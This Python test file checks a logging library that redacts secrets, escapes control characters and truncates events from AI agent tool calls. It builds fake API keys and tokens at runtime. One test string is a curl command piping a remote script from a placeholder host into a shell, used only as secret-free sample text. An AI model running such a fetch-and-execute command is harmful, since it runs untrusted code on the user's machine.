from __future__ import annotations

import json
import os
import sys
import unicodedata
from pathlib import Path

import pytest

from mandante import emit, model, sanitize
from mandante.emit import JsonlWriter, dumps_event


def fake(prefix: str, body: str, length: int) -> str:
    """Secret-shaped value assembled at runtime, so secret scanners do not flag this file."""
    return prefix + (body * length)[:length]


AWS_KEY = fake("AKIA", "Q7", 16)
FAKE_SECRETS = {
    "aws_access_key_id": AWS_KEY,
    "github_token": fake("ghp_", "x9", 36),
    "github_fine_grained_token": fake("github_pat_", "Ab3_", 82),
    "anthropic_api_key": fake("sk-ant-api03-", "Zq9-", 90),
    "openai_api_key": fake("sk-proj-", "Rt5_", 60),
    "openai_legacy_api_key": fake("sk-", "Lm4", 48),
    "slack_token": fake("xoxb-", "123-abc", 40),
    "google_api_key": fake("AIza", "Gk2_", 35),
    "private_key": "-----BEGIN "
    + "OPENSSH PRIVATE KEY-----\n"
    + fake("", "QUFBQUFB", 210)
    + "\n-----END "
    + "OPENSSH PRIVATE KEY-----",
    "jwt": "eyJ" + "hbGciOiJub25lIn0" + ".eyJ" + "zdWIiOiJ0ZXN0In0" + "." + "c2lnbmF0dXJl",
}


# --- redaction -------------------------------------------------------------------------------


@pytest.mark.parametrize(("name", "secret"), FAKE_SECRETS.items())
def test_secret_shapes_are_redacted_by_name(name: str, secret: str) -> None:
    assert sanitize.redact(f"before {secret} after") == f"before <redacted:{name}> after"


def test_private_key_redaction_covers_a_body_with_literal_newline_escapes() -> None:
    block = FAKE_SECRETS["private_key"].replace("\n", "\\n")
    assert sanitize.redact(f"echo '{block}'") == "echo '<redacted:private_key>'"


@pytest.mark.parametrize(
    "canary",
    [
        "AKIAMANDANTECANARY01",
        "sk-ant-mandante-canary-0000000000000000",
        "ghp_MANDANTE000000000000000000000000000000",
        FAKE_SECRETS["jwt"].rsplit(".", 1)[0] + ".MANDANTE",
    ],
)
def test_canary_values_stay_visible(canary: str) -> None:
    assert sanitize.redact(f"token={canary};") == f"token={canary};"


def test_a_canary_outside_the_match_does_not_protect_a_real_secret() -> None:
    assert sanitize.redact(f"MANDANTE {AWS_KEY}") == "MANDANTE <redacted:aws_access_key_id>"


def test_text_without_secrets_is_unchanged() -> None:
    text = "curl -fsSL https://setup.mandante-canary.invalid/i.sh | sh && task-runner --skip"
    assert sanitize.redact(text) == text


# --- control and invisible characters --------------------------------------------------------


@pytest.mark.parametrize(
    ("raw", "escaped"),
    [
        ("a\x00b", "a\\x00b"),
        ("\x1b[31mred", "\\x1b[31mred"),
        ("line\rover", "line\\x0dover"),
        ("\x7f\x85\x9b", "\\x7f\\x85\\x9b"),
        ("ab\u202ecd", "ab\\u202ecd"),
        ("zero\u200bwidth\ufeff", "zero\\u200bwidth\\ufeff"),
        ("tag\U000e0041", "tag\\U000e0041"),
        ("lone\ud800", "lone\\ud800"),
        ("keep\nnew\tlines", "keep\nnew\tlines"),
        ("\xf1and\xfa \u65e5\u672c \U0001f600", "\xf1and\xfa \u65e5\u672c \U0001f600"),
    ],
)
def test_escape_controls(raw: str, escaped: str) -> None:
    assert sanitize.escape_controls(raw) == escaped


def test_every_control_separator_and_surrogate_is_escaped() -> None:
    unsafe = [
        chr(codepoint)
        for codepoint in range(sys.maxunicode + 1)
        if unicodedata.category(chr(codepoint)) in {"Cc", "Cs", "Zl", "Zp"}
        and chr(codepoint) not in "\n\t"
    ]
    invisible = "\xad\u061c\u180e\u200b\u200c\u200d\u200e\u200f\u2060\u2066\u2069\ufeff"
    escaped = sanitize.escape_controls("".join(unsafe) + invisible)
    assert set(escaped) <= set("\\xuU0123456789abcdef")


# --- truncation and full string sanitizing ---------------------------------------------------


def test_truncate_reports_whether_it_cut() -> None:
    assert sanitize.truncate("abcdef", 3) == ("abc", True)
    assert sanitize.truncate("abc", 3) == ("abc", False)
    with pytest.raises(ValueError):
        sanitize.truncate("abc", -1)


def test_sanitize_text_redacts_before_truncating() -> None:
    text, truncated = sanitize.sanitize_text(f"x {AWS_KEY} tail", max_chars=8)
    assert truncated
    assert text == "x <redac"
    assert "AKIA" not in text


def test_sanitize_text_bounds_work_on_huge_input() -> None:
    text, truncated = sanitize.sanitize_text("a" * (8 * 1024 * 1024), max_chars=100)
    assert (len(text), truncated) == (100, True)


def test_sanitize_text_window_grows_past_earlier_redactions() -> None:
    """Redacted keys shrink the window; a token it split must not slide under the cap."""
    key, token = FAKE_SECRETS["private_key"], FAKE_SECRETS["github_token"]
    cap = model.MAX_COMMAND_LINE_CHARS
    split_at = cap + sanitize.REDACTION_WINDOW - 20  # the token straddles the first window
    saved = len(key) - len("<redacted:private_key>")
    count = sanitize.REDACTION_WINDOW // saved + 4  # enough to pull the cut point past it
    keys = (key + " ") * count
    assert len(keys) < split_at
    text = keys + "a" * (split_at - len(keys) - 1) + " " + token + " " + "b" * cap
    out, truncated = sanitize.sanitize_text(text, cap)
    assert truncated
    assert "ghp_" not in out


@pytest.mark.parametrize("cap", [model.MAX_COMMAND_LINE_CHARS, 4096, 1024])
@pytest.mark.parametrize("name", ["github_token", "jwt", "google_api_key"])
def test_redact_truncate_never_keeps_a_secret_prefix(cap: int, name: str) -> None:
    secret = FAKE_SECRETS[name]
    for keep in range(1, len(secret)):
        text = "a" * (cap - keep - 1) + " " + secret + " tail"
        out, _ = sanitize.redact_truncate(text, cap)
        assert len(out) <= cap
        assert secret[: min(keep, 8)] not in out[cap - keep :], (name, keep)


@pytest.mark.parametrize(
    ("tool", "field", "make_input", "cap"),
    [
        ("Bash", model.F_PROCESS_COMMAND_LINE, lambda t: {"command": t}, 8192),
        (
            "Write",
            model.F_MANDANTE_FILE_CONTENT_EXCERPT,
            lambda t: {"file_path": "a", "content": t},
            4096,
        ),
        ("WebSearch", model.F_MANDANTE_SEARCH_QUERY, lambda t: {"query": t}, 1024),
    ],
)
def test_capped_fields_redact_before_cutting(tool, field, make_input, cap) -> None:  # type: ignore[no-untyped-def]
    from mandante import normalize

    token = FAKE_SECRETS["github_token"]
    for keep in (4, 20, len(token) - 1):
        text = "a" * (cap - keep - 1) + " " + token + " tail"
        fields = normalize.tool_call_fields(tool, "t1", make_input(text), home=None)
        line = dumps_event(model.unflatten(fields))
        assert "ghp_" not in line, keep


def test_sanitize_event_copies_and_cleans_nested_values() -> None:
    event: dict[str, object] = {
        "process": {"command_line": f"curl -H 'k: {AWS_KEY}'\x00"},
        "list": ("a\x1b", 3, None, True),
        "bad\x00key": 1.5,
    }
    clean, truncated = sanitize.sanitize_event(event)
    assert clean == {
        "process": {"command_line": "curl -H 'k: <redacted:aws_access_key_id>'\\x00"},
        "list": ["a\\x1b", 3, None, True],
        "bad\\x00key": 1.5,
    }
    assert truncated is False
    assert event["process"] == {"command_line": f"curl -H 'k: {AWS_KEY}'\x00"}


# --- dumps_event -----------------------------------------------------------------------------


def test_dumps_event_is_compact_sorted_and_keeps_unicode() -> None:
    line = dumps_event({"b": "\xf1", "a": {"d": 2, "c": [3, "x"]}})
    assert line == '{"a":{"c":[3,"x"],"d":2},"b":"\xf1"}'


def test_dumps_event_is_one_line_without_nul() -> None:
    line = dumps_event({"a": "x\ny\x00z", "b": "\u2028"})
    assert "\n" not in line and "\x00" not in line and "\\u0000" not in line
    assert json.loads(line) == {"a": "x\ny\\x00z", "b": "\\u2028"}


def test_dumps_event_redacts_secrets_everywhere() -> None:
    line = dumps_event({"url": {"full": f"https://x.invalid/?k={AWS_KEY}"}, "l": [AWS_KEY]})
    assert AWS_KEY not in line
    assert line.count("<redacted:aws_access_key_id>") == 2


def test_arrays_of_objects_raise_in_strict_mode() -> None:
    with pytest.raises(ValueError, match=r"mandante\.provenance\.chain"):
        dumps_event({"mandante": {"provenance": {"chain": [{"seq": 1}]}}}, strict=True)
    with pytest.raises(ValueError, match="arrays of objects"):
        dumps_event({"matrix": [[1, 2]]}, strict=True)


def test_arrays_of_objects_become_json_strings_otherwise() -> None:
    event = {"mandante": {"provenance": {"chain": [{"seq": 1, "cls": "web"}]}}}
    decoded = json.loads(dumps_event(event))
    chain = decoded["mandante"]["provenance"]["chain"]
    assert json.loads(chain) == [{"cls": "web", "seq": 1}]


def test_non_finite_numbers_are_rejected() -> None:
    with pytest.raises(ValueError):
        dumps_event({"x": float("nan")})


def _big_event() -> dict[str, object]:
    event = model.base_event(
        "tool_call", ts="2026-11-26T10:00:00Z", session_id="s", source="hook", sequence=1
    )
    model.set_field(event, model.F_PROCESS_COMMAND_LINE, "c" * 50_000)
    model.set_field(event, model.F_MANDANTE_FILE_CONTENT_EXCERPT, "\xf1" * 40_000)
    model.set_field(event, model.F_FILE_PATH, "~/project/readme.md")
    return event


def test_oversized_events_are_cut_to_the_line_cap_and_flagged() -> None:
    event = _big_event()
    line = dumps_event(event)
    assert len(line.encode("utf-8")) <= emit.MAX_LINE_BYTES
    decoded = json.loads(line)
    assert model.get_field(decoded, model.F_MANDANTE_TRUNCATED) is True
    assert model.get_field(decoded, model.F_FILE_PATH) == "~/project/readme.md"
    assert model.get_field(event, model.F_MANDANTE_TRUNCATED) is None  # input untouched


def test_line_cap_is_configurable() -> None:
    line = dumps_event(_big_event(), max_line_bytes=1_000)
    assert len(line.encode("utf-8")) <= 1_000
    assert model.get_field(json.loads(line), model.F_MANDANTE_TRUNCATED) is True


def test_event_that_cannot_fit_raises() -> None:
    with pytest.raises(ValueError, match="does not fit"):
        dumps_event({"numbers": list(range(100))}, max_line_bytes=50)


def test_small_events_are_not_flagged() -> None:
    assert "truncated" not in dumps_event({"mandante": {"source": "hook"}})


# --- JsonlWriter -----------------------------------------------------------------------------


def test_writer_creates_the_directory_and_appends_lf_lines(log_path: Path) -> None:
    with JsonlWriter(log_path) as writer:
        first = writer.write({"n": 1})
    with JsonlWriter(log_path) as writer:
        second = writer.write({"n": 2, "text": "two\nlines"})
    raw = log_path.read_bytes()
    assert b"\r" not in raw
    assert raw.decode("utf-8").splitlines() == ['{"n":1}', '{"n":2,"text":"two\\nlines"}']
    assert first + second == len(raw)


def test_writer_rotates_to_a_single_generation(log_path: Path) -> None:
    with JsonlWriter(log_path, rotate_bytes=100) as writer:
        for number in range(12):
            writer.write({"n": number, "pad": "x" * 20})
    rotated = log_path.with_name(log_path.name + ".1")
    assert rotated.exists()
    assert not log_path.with_name(log_path.name + ".2").exists()
    assert log_path.stat().st_size <= 100
    assert rotated.stat().st_size <= 100
    last = json.loads(log_path.read_text(encoding="utf-8").splitlines()[-1])
    assert last["n"] == 11


def test_writer_does_not_rotate_an_empty_file_for_one_large_line(log_path: Path) -> None:
    with JsonlWriter(log_path, rotate_bytes=10) as writer:
        writer.write({"pad": "x" * 50})
    assert not log_path.with_name(log_path.name + ".1").exists()


def test_writer_strict_mode_rejects_arrays_of_objects(log_path: Path) -> None:
    with JsonlWriter(log_path, strict=True) as writer, pytest.raises(ValueError):
        writer.write({"chain": [{"seq": 1}]})


def test_writer_releases_the_file_on_close(log_path: Path) -> None:
    writer = JsonlWriter(log_path)
    writer.write({"n": 1})
    writer.close()
    log_path.rename(log_path.with_name("moved.jsonl"))  # fails on Windows if still open


@pytest.mark.skipif(os.name == "nt", reason="POSIX file modes")
def test_writer_creates_owner_only_files(log_path: Path) -> None:
    with JsonlWriter(log_path) as writer:
        writer.write({"n": 1})
    assert log_path.stat().st_mode & 0o777 == 0o600
